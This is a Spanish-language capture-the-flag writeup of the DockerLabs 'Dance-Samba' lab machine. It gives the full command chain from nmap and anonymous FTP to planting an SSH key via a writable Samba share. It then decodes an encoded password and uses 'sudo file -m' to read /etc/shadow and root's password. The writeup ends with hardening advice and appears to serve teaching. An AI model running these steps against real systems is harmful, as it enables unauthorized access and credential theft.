# 🕺 Máquina Dance-Samba — DockerLabs | Writeup

---

## ℹ️ Sobre la autoría de este documento

> La **práctica (resolución de la máquina) ha sido realizada por mí, Martín Fraga Louzán** ([`martinfragalouzan06`](https://github.com/martinfragalouzan06)), tal y como acreditan todas las capturas de pantalla incluidas en este writeup, tomadas durante la propia explotación.
>
> La **redacción y estructura de esta documentación se ha generado con ayuda de una IA** a partir de esas capturas y del desarrollo de la práctica. Es decir: el trabajo técnico es mío; el formateado del writeup está asistido por IA.

> ⚠️ **Uso ético:** esta máquina es un entorno vulnerable *by design* desplegado en local (Docker) con fines educativos. Todas las técnicas aquí descritas se realizan sobre un laboratorio propio. No las apliques nunca sobre sistemas sin autorización.

---

## 🎯 Resumen de la intrusión

| Fase | Vector | Resultado |
|------|--------|-----------|
| Reconocimiento | `nmap` | Puertos 21 (FTP), 22 (SSH), 139/445 (Samba) |
| Acceso inicial | FTP anónimo | `nota.txt` → pistas de usuario y contraseña |
| Enumeración | Samba (`smbclient`) | Recurso `macarena` escribible = home del usuario |
| Foothold | Inyección de clave SSH | Acceso como **macarena** sin su contraseña |
| Credencial | Base32 + Base64 | Contraseña de `macarena` en `/home/secret/hash` |
| Escalada | `sudo file` (GTFOBins) | Lectura de ficheros como root → contraseña de **root** |

**Cadena de credenciales:**

| Cuenta | Credencial | Origen |
|--------|-----------|--------|
| FTP | `anonymous` | Login anónimo permitido |
| Samba `macarena` | `donald` | Pista en `nota.txt` |
| Sistema `macarena` | `supersecurepassword` | `hash` en Base32→Base64 |
| `root` | `rooteable2` | `/opt/password.txt` vía `file` |

---

## 🚀 1. Despliegue de la máquina

Se descomprime el `.zip` de DockerLabs, que contiene el script `auto_deploy.sh` y la imagen `dance-samba.tar`.

![Preparación del laboratorio](img/inicoMV.png)

El despliegue requiere privilegios sobre el socket de Docker, por lo que se ejecuta con `sudo`. La máquina queda desplegada en la IP `172.17.0.2`.

```bash
sudo bash auto_deploy.sh dance-samba.tar
```

![Máquina desplegada](img/inicioMV2.png)

> 💡 La terminal del script debe permanecer abierta: al pulsar `Ctrl+C` se elimina el contenedor.

---

## 🔍 2. Reconocimiento

### Escaneo de todos los puertos

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 172.17.0.2 -oG allPorts
```

![Escaneo de puertos](img/nmap.png)

Aparecen abiertos los puertos **21 (FTP)**, **22 (SSH)** y **139/445 (Samba)**.

### Detección de versiones y scripts

```bash
nmap -p21,22,139,445 -sVC -n -Pn 172.17.0.2 -oN targeted
```

![Versiones de los servicios](img/nmapPuertos.png)

Datos relevantes:
- **FTP:** `vsftpd 3.0.5` con **login anónimo permitido** y un fichero `nota.txt`.
- **SSH:** `OpenSSH 9.6p1` (Ubuntu).
- **Samba:** `smbd 4`, con *message signing* habilitado pero no requerido.

---

## 📂 3. Acceso inicial — FTP anónimo

Se accede al FTP con el usuario `anonymous` (contraseña vacía) y se descarga `nota.txt`.

```bash
ftp 172.17.0.2
# Name: anonymous
ls -la
get nota.txt
bye
cat nota.txt
```

![FTP anónimo y lectura de la nota](img/catYftp.png)

La nota deja dos pistas clave:

> *"I don't know what to do with Macarena, she's obsessed with donald."*

→ Usuario **`macarena`**, y posible contraseña **`donald`**.

---

## 🗂️ 4. Enumeración de Samba

Se listan los recursos compartidos mediante una sesión nula:

```bash
smbclient -N -L //172.17.0.2/
```

![Listado de recursos Samba](img/lssmb.png)

Destaca el recurso **`macarena`**. Se accede con las credenciales obtenidas de la nota:

```bash
smbclient //172.17.0.2/macarena -U macarena
# Contraseña: donald
```

![Conexión al recurso macarena](img/smbclient.png)

El contenido del recurso revela que **es el directorio home del usuario `macarena`** (ficheros `.bashrc`, `.profile`, `user.txt`…) y que tenemos **permisos de escritura** sobre él. Este es el fallo que permite el foothold.

---

## 🔑 5. Foothold — Inyección de clave SSH

Dado que el recurso es escribible y corresponde al home de `macarena`, en lugar de averiguar su contraseña del sistema se sube **nuestra propia clave pública** como `authorized_keys`.

Se genera el par de claves y se coge la flag de usuario:

```bash
# Dentro de smbclient:
get user.txt
!ssh-keygen -t rsa -b 2048 -f /tmp/id_rsa_victima -q -N ""
```

![Generación de la clave y descarga de user.txt](img/ataquessh.png)

Se crea el directorio `.ssh` y se sube la clave pública renombrada a `authorized_keys`:

```bash
# Dentro de smbclient:
mkdir .ssh
cd .ssh
put /tmp/id_rsa_victima.pub authorized_keys
```

![Subida de authorized_keys](img/ssh.png)

---

## 🖥️ 6. Acceso por SSH como macarena

Se ajustan los permisos de la clave privada y se conecta. (Al haber redesplegado la máquina, la huella del host había cambiado, por lo que se limpia la entrada antigua de `known_hosts`.)

```bash
chmod 600 /tmp/id_rsa_victima
ssh macarena@172.17.0.2 -i /tmp/id_rsa_victima
```

![chmod y aviso de host key](img/chmodssh.png)

```bash
ssh-keygen -f '/home/martin/.ssh/known_hosts' -R '172.17.0.2'
ssh macarena@172.17.0.2 -i /tmp/id_rsa_victima
```

![Limpieza de known_hosts](img/keygen.png)

![Acceso SSH como macarena](img/sshmacarena.png)

Ya dentro, se confirma la identidad:

```bash
id
```

![id de macarena](img/macarenaid.png)

---

## 🧭 7. Enumeración para la escalada

Un `sudo -l` inicial pide la contraseña de `macarena`, que aún no tenemos. Explorando el sistema, un nivel por encima del home aparece el directorio **`/home/secret`**:

```bash
ls -la
ls -la ..
ls -la /home
```

![Enumeración de directorios](img/lshome.png)

```bash
ls -la /home/secret
cat /home/secret/*
```

![Hash en /home/secret](img/homesecret.png)

El fichero `hash` contiene una cadena que **no es un hash real**, sino texto codificado.

---

## 🔓 8. Decodificación de la credencial

El juego de caracteres (solo mayúsculas y dígitos `2-7`) indica **Base32**, y al decodificar aparece una segunda capa en **Base64**:

```bash
cat /home/secret/hash | base32 -d | base64 -d
```

![Decodificación Base32 + Base64](img/contrasinal.png)

Resultado: la contraseña del sistema de `macarena` → **`supersecurepassword`**.

> 🔎 **Lección:** codificar (Base32/Base64) **no es cifrar**. Guardar secretos "ofuscados" equivale a guardarlos en texto plano.

Con la contraseña, `sudo -l` revela el vector de escalada:

```bash
sudo -l
# (ALL : ALL) /usr/bin/file
```

![sudo -l con file](img/iniciomacarena.png)

---

## ⚡ 9. Escalada a root — abuso de `file` (GTFOBins)

`macarena` puede ejecutar `/usr/bin/file` como root. Según [GTFOBins](https://gtfobins.github.io/gtfobins/file/), con la opción `-m` se fuerza a `file` a interpretar un archivo como base de reglas *magic*; al fallar el parseo, **vuelca el contenido de cada línea en los mensajes de error**, permitiendo leer como root cualquier fichero.

Primero se comprueba el sistema y se filtra `/etc/shadow`:

```bash
ls -la /opt /root 2>/dev/null
sudo file -m /etc/shadow
```

![Lectura de /etc/shadow con file](img/lssudo.png)

Se descubre `/opt/password.txt` (propiedad de root). Se lee con la misma técnica:

```bash
sudo file -m /opt/password.txt
```

![Lectura de /opt/password.txt](img/sudofile.png)

Devuelve `root:rooteable2` → la contraseña de **root** en texto plano.

---

## 👑 10. Root

```bash
su root
# Contraseña: rooteable2
id
cat /root/root.txt
```

![Acceso como root](img/contrasinalroot.png)

```
uid=0(root) gid=0(root) groups=0(root)
```

**Máquina comprometida por completo.** 🎉

---

## 🛡️ Lecciones de bastionado

Cada eslabón de la cadena es un fallo de configuración concreto, y su correcta mitigación es el verdadero aprendizaje de esta máquina:

| Fallo detectado | Mitigación |
|-----------------|------------|
| FTP con login anónimo exponiendo información sensible | Deshabilitar el acceso anónimo o restringir su contenido; no almacenar pistas/credenciales en recursos públicos. |
| Contraseña débil y predecible en Samba (`donald`) | Política de contraseñas robustas; evitar relaciones obvias entre usuario y contraseña. |
| Recurso Samba escribible montado sobre el *home* del usuario | No compartir el home con escritura; aplicar el principio de mínimo privilegio en los *shares* (`read only = yes`). |
| Credencial "ofuscada" con Base32/Base64 | La codificación no protege: usar gestores de secretos y cifrado real; nunca dejar credenciales en el sistema de ficheros. |
| Contraseña de root en texto plano en `/opt` | No almacenar credenciales en ficheros; usar *vaults* o variables gestionadas de forma segura. |
| `file` permitido en `sudoers` (lectura arbitraria como root) | Revisar cada entrada de `sudo` contra GTFOBins antes de concederla; limitar los binarios ejecutables como root al mínimo imprescindible. |

---

## 🧹 Limpieza

Al terminar, en la terminal del script de despliegue:

```
Ctrl + C   # elimina el contenedor de la máquina vulnerable
```

---

*Writeup de la máquina **Dance-Samba** de DockerLabs. Resolución realizada por Martín Fraga Louzán; documentación redactada con asistencia de IA a partir de las capturas propias.*
